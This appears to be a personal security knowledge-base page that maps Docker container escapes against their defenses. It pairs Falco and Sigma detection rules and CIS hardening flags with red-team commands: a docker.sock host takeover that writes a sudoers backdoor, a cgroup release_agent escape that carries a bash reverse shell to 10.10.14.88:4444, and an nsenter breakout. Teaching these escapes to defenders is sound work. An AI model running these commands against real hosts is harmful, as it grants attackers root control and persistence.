---
title: "Docker Mastery Roadmap: Zero to Production & DevSecOps"
aliases:
  - "Docker Roadmap"
  - "Container Security Matrix"
  - "Container Escape & Hardening Guide"
tags:
  - devsecops/containers
  - docker/mastery
  - security/hardening
  - red-team/container-escape
  - blue-team/falco
  - mitre/t1611
date_created: 2026-09-26
last_modified: 2026-09-27
status: evergreen
classification: public
summary: "Dual-lens container security roadmap covering Docker architecture, cgroup escape vectors, docker.sock host takeovers, Falco runtime detection, and CIS Docker Benchmark hardening."
---

<!-- BREADCRUMB -->
<div style="font-family: monospace; font-size: 11px; color: #4d6980; margin-bottom: 12px; letter-spacing: 0.5px;">
  The Codex / [[02 - DevSecOps/02 - DevSecOps|02 - DevSecOps]] / <span style="color: #00ff66;">Docker Roadmap</span>
</div>

<div class="mission-header" style="border-top: 3px solid #00ff66;">
  <div class="mission-top-strip">
    <span class="mission-id">[DEVSECOPS // CONTAINER_RUNTIME_SECURITY]</span>
    <span class="mission-clearance">STANDARDS: CIS DOCKER BENCHMARK // NIST SP 800-190</span>
  </div>
  <h1 class="mission-title">DOCKER MASTERY &amp; <span class="accent-emerald">CONTAINER RUNTIME</span> <span class="accent-crimson">SECURITY</span></h1>
  <div style="color: #8faec5; font-size: 13px; line-height: 1.5;">
    Comprehensive dual-lens operational roadmap bridging containerization engineering, CI/CD shift-left security, breakout weaponization, and Falco behavioral runtime defense.
  </div>
  <div class="mission-metrics-row">
    <div class="mission-metric">ISOLATION: <strong>NAMESPACES + CGROUPS v2</strong></div>
    <div class="mission-metric">BREAKOUT RISK: <strong style="color: #ff0055;">T1611 (ESCAPE TO HOST)</strong></div>
    <div class="mission-metric">RUNTIME DEFENSE: <strong style="color: #00f0ff;">FALCO / SECCOMP / APPARMOR</strong></div>
  </div>
</div>

<div class="glass-box topic-devsecops" style="margin: 18px 0;">
  <div class="glass-header">
    <span class="glass-title">
      <span class="pulse-dot"></span> CONTAINER SECURITY &amp; PIPELINE MATRIX
    </span>
    <span class="hud-badge badge-devsecops">PHASE: ZERO &rarr; PRO</span>
  </div>
  <div class="hud-grid">
    <div class="hud-card topic-devsecops">
      <div class="hud-label">TOTAL MILESTONES</div>
      <div class="hud-value">14 PHASES</div>
    </div>
    <div class="hud-card topic-devsecops">
      <div class="hud-label">ORCHESTRATION TARGET</div>
      <div class="hud-value">KUBERNETES / GITOPS</div>
    </div>
    <div class="hud-card topic-devsecops">
      <div class="hud-label">CIS BENCHMARK</div>
      <div class="hud-value">VERSION 1.6.0</div>
    </div>
    <div class="hud-card topic-devsecops">
      <div class="hud-label">DEFAULT RUNTIME</div>
      <div class="hud-value"><span class="hud-badge badge-neon">ROOTLESS ENGINE</span></div>
    </div>
  </div>
</div>

> [!theory] The Core Container Abstraction
> Containers are **not** virtual machines. A container is simply an isolated Linux process executing on the host kernel constrained by **Namespaces** (PID, Net, Mount, IPC, UTS, User) and throttled by **Control Groups (cgroups)**. When these constraints are misconfigured, the boundary between container and host dissolves completely. Review kernel primitives in [[01 - Offensive Security/Linux Process & System Internals Command Map|Linux Process Internals]].

---

## 🗺️ Non-Mermaid Progressive Milestone Roadmap

<div class="tactical-pipeline" style="margin: 20px 0;">
  <div class="pipeline-node is-active">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">01</span>
      <span class="hud-badge badge-neon">FOUNDATION</span>
    </div>
    <div class="pipeline-node-title">Phases 0–3: Core Containers</div>
    <div class="pipeline-node-desc">Linux primitives, container lifecycles, and multi-stage Dockerfile builds.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">02</span>
      <span class="hud-badge badge-cyan">NETWORK</span>
    </div>
    <div class="pipeline-node-title">Phases 4–6: Compose &amp; Storage</div>
    <div class="pipeline-node-desc">Bridge/Overlay networking, persistent named volumes, and multi-service orchestration.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-danger">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">03</span>
      <span class="hud-badge badge-crimson">SECURITY</span>
    </div>
    <div class="pipeline-node-title">Phases 7–11: DevSecOps Hardening</div>
    <div class="pipeline-node-desc">Trivy vulnerability gates, Seccomp profiles, AppArmor, and Rootless execution.</div>
  </div>
  <div class="pipeline-arrow">➔</div>
  <div class="pipeline-node is-violet">
    <div class="pipeline-step-meta">
      <span class="pipeline-step-num">04</span>
      <span class="hud-badge" style="background: rgba(176,38,255,0.2); border: 1px solid #b026ff; color:#b026ff;">SCALE</span>
    </div>
    <div class="pipeline-node-title">Phases 12–14: Cloud &amp; K8s</div>
    <div class="pipeline-node-desc">Cluster deployment, GitOps CI/CD integration, and Kubernetes pod security admission.</div>
  </div>
</div>

---

# ⚔️ SECTION 01 // RED TEAM OPERATIONS
*Container Breakouts, Docker Socket Takeovers, Privileged Escapes &amp; Capability Abuse*

### 1. Vector A: Docker Daemon Socket Exposure (`/var/run/docker.sock`)

Mounting the host's `/var/run/docker.sock` inside a container is equivalent to granting full root access to the physical host. Any process inside the container can command the Docker daemon to spawn a privileged container with the entire host root filesystem mounted.

> [!code-red]
> ```bash
> # 1. Verify access to docker socket inside compromised container
> ls -l /var/run/docker.sock
> 
> # 2. Instant Host Root Breakout: Spawn container with host root mounted to /host
> docker run -it --rm -v /:/host alpine chroot /host /bin/bash
> 
> # 3. Alternative without docker CLI binary (Raw UNIX Socket REST API via curl)
> curl --unix-socket /var/run/docker.sock http://localhost/images/json
> 
> # Create malicious container via Docker REST API
> curl -X POST -H "Content-Type: application/json" \
>   --unix-socket /var/run/docker.sock \
>   http://localhost/containers/create?name=pwned \
>   -d '{"Image":"alpine","Cmd":["/bin/sh","-c","echo \"pwned ALL=(ALL) NOPASSWD:ALL\" >> /host/etc/sudoers"],"Binds":["/:/host"]}'
> 
> # Start container to write sudoers privilege
> curl -X POST --unix-socket /var/run/docker.sock http://localhost/containers/pwned/start
> ```

### 2. Vector B: Privileged Container Escape (`--privileged`)

When a container runs with `--privileged`, kernel seccomp, AppArmor, and capability restrictions are disabled. The container can interact directly with host hardware and cgroup subsystems.

> [!code-red]
> ```bash
> # Classic cgroup release_agent Container Breakout
> # 1. Create a cgroup controller mount
> mkdir -p /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp
> mkdir -p /tmp/cgrp/x
> 
> # 2. Enable notify_on_release flag
> echo 1 > /tmp/cgrp/x/notify_on_release
> 
> # 3. Resolve host filesystem path of current container
> host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
> 
> # 4. Write reverse shell payload into container filesystem
> echo '#!/bin/sh' > /cmd.sh
> echo "bash -i >& /dev/tcp/10.10.14.88/4444 0>&1" >> /cmd.sh
> chmod +x /cmd.sh
> 
> # 5. Point release_agent to the script on host and trigger execution
> echo "$host_path/cmd.sh" > /tmp/cgrp/release_agent
> sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
> ```

### 3. Container Breakout Decision Matrix

<div class="decision-matrix" style="margin: 18px 0;">
  <div class="decision-trigger-box">
    <span class="decision-trigger-label">INSPECTION</span>
    <span class="decision-trigger-text">Container Execution Context &amp; Host Isolation Permeability</span>
  </div>
  <div class="decision-branches-grid">
    <div class="decision-branch-card branch-opt-a" style="border-left: 3px solid #ff0055;">
      <div class="branch-condition" style="color: #ff0055;">⚡ SOCKET MOUNT DETECTED</div>
      <div class="branch-action">`/var/run/docker.sock` Mount Escape</div>
      <div class="branch-subtext">Spawn root container with <code>-v /:/host</code> or issue curl commands to UNIX socket to compromise <code>/etc/shadow</code>.</div>
    </div>
    <div class="decision-branch-card branch-opt-b" style="border-left: 3px solid #ffb800;">
      <div class="branch-condition" style="color: #ffb800;">⚡ PRIVILEGED FLAG DETECTED</div>
      <div class="branch-action">Cgroup `release_agent` Exploit</div>
      <div class="branch-subtext">Exploits kernel cgroup notification dispatcher to execute ring-0 host commands directly out of container rootfs.</div>
    </div>
    <div class="decision-branch-card branch-opt-c" style="border-left: 3px solid #00f0ff;">
      <div class="branch-condition" style="color: #00f0ff;">⚡ HOST PID NAMESPACE (`--pid=host`)</div>
      <div class="branch-action">Host Process Injection via `nsenter`</div>
      <div class="branch-subtext">Run <code>nsenter -t 1 -m -u -i -n /bin/bash</code> to transition directly into PID 1 host namespace.</div>
    </div>
  </div>
</div>

---

# 🛡️ SECTION 02 // BLUE & PURPLE TEAM DEFENSE
*Falco Runtime Rules, CIS Hardening, Seccomp Sandboxing &amp; Sigma Detection*

### 1. Dual-Lens Container Defense Architecture

<div class="dual-lens-panel" style="margin: 18px 0;">
  <div class="lens-card lens-red">
    <div class="lens-header">
      <span>⚔️ RED TEAM ATTACK VECTOR</span>
      <span class="hud-badge badge-crimson">MITRE: T1611</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>Docker Daemon Socket Host Takeover:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #ff0055; background: rgba(255,0,85,0.1); padding: 6px; border-radius: 4px;">
        docker -H unix:///var/run/docker.sock run -v /:/host alpine
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Adversary leverages accessible Docker socket from within an unprivileged web application container to escape to host root.</p>
    </div>
  </div>
  <div class="lens-card lens-blue">
    <div class="lens-header">
      <span>🛡️ BLUE TEAM DETECTION SIGNATURE</span>
      <span class="hud-badge badge-cyan">FALCO / EBPF / AUDITD</span>
    </div>
    <div style="font-size: 12px; color: #e0f7ff; line-height: 1.5;">
      <strong>Falco Runtime Threat Rule:</strong>
      <div style="margin-top: 6px; font-family: monospace; font-size: 11px; color: #00f0ff; background: rgba(0,240,255,0.1); padding: 6px; border-radius: 4px;">
        rule: Contact Docker Socket in Container | priority: CRITICAL
      </div>
      <p style="margin-top: 8px; font-size: 11px; color: #8faec5;">Triggers real-time alert and kills container if any process opens a connection to <code>/var/run/docker.sock</code>.</p>
    </div>
  </div>
</div>

### 2. Falco Behavioral Runtime Detection Rules

> [!code-blue]
> ```yaml
> # Falco Security Rule: Container Accessing Docker Socket
> - rule: Docker Socket Accessed Inside Container
>   desc: Detects an attempt to communicate with the Docker daemon socket from inside a container.
>   condition: >
>     container and
>     (evt.type in (open, openat, openat2) and evt.name = "/var/run/docker.sock") or
>     (evt.type = connect and fd.name = "/var/run/docker.sock")
>   output: "CRITICAL: Docker socket accessed from container (user=%user.name container_id=%container.id image=%container.image.repository cmd=%proc.cmdline)"
>   priority: CRITICAL
>   tags: [container, mitre_t1611, persistence]
> 
> # Falco Security Rule: Privileged Container Started
> - rule: Launch Privileged Container
>   desc: Detects the launch of a container running in privileged mode.
>   condition: >
>     container_started and container.privileged = true
>   output: "WARNING: Privileged container started (image=%container.image.repository id=%container.id)"
>   priority: WARNING
>   tags: [container, cis_benchmark]
> ```

### 3. Production Sigma Rule: Docker Daemon UNIX Socket Abuse

> [!code-blue]
> ```yaml
> title: Suspicious Access to Docker UNIX Socket
> id: 3a9184b2-0199-4c22-b518-e21958aa9142
> status: production
> description: Detects processes communicating with /var/run/docker.sock outside of authorized administrative tools.
> author: GHOST_NET Blue Team Lead
> references:
>   - https://attack.mitre.org/techniques/T1611/
> tags:
>   - attack.privilege_escalation
>   - attack.t1611
> logsource:
>   category: file_access
>   product: linux
> detection:
>   selection:
>     TargetFilename: '/var/run/docker.sock'
>   filter_legit:
>     Image:
>       - '/usr/bin/dockerd'
>       - '/usr/bin/docker'
>       - '/usr/bin/containerd'
>   condition: selection and not filter_legit
> falsepositives:
>   - Authorized CI/CD runner agents (add specific runner daemon paths to filter)
> level: high
> ```

### 4. CIS Docker Benchmark Hardening Matrix

| Benchmark Ref | Control Description | Recommended Implementation Flag |
| :--- | :--- | :--- |
| **CIS 5.1** | Enforce AppArmor Profile | `--security-opt apparmor=docker-default` |
| **CIS 5.2** | Enforce Default Seccomp Profile | `--security-opt seccomp=/etc/docker/seccomp.json` |
| **CIS 5.3** | Restrict Linux Kernel Capabilities | `--cap-drop=ALL --cap-add=NET_BIND_SERVICE` |
| **CIS 5.4** | Prevent Privilege Escalation | `--security-opt no-new-privileges:true` |
| **CIS 5.7** | Mount Root Filesystem as Read-Only | `--read-only --tmpfs /tmp` |
| **CIS 5.25** | Enforce Non-Root Execution | Dockerfile: `USER 10001:10001` |

---

## 🔗 Neural Links & Context
* **Master Vault Hub:** [[01 - Offensive Security/The Codex Neural Hub|The Codex Neural Hub]]
* **DevSecOps Pillar MOC:** [[02 - DevSecOps/02 - DevSecOps|02 - DevSecOps Domain Hub]]
* **Host Kernel Mapping:** [[01 - Offensive Security/Linux Process & System Internals Command Map|Linux Process Internals Map]]
* **Privilege Escalation:** [[01 - Offensive Security/Privilege Escalation|Local Privilege Escalation (Root UID 0)]]
* **Surface Baseline:** [[01 - Offensive Security/Attack Surface Telemetry & Threat Defense Nexus|Attack Surface Telemetry &amp; Threat Defense Nexus]]
* **Incident Triage:** [[00 - Incident Response/Nexus Incident|Nexus Incident Forensic Triage]]

---
## 🔗 Domain Connection
- [[02 - DevSecOps/02 - DevSecOps|♾️ 02 - DevSecOps]]
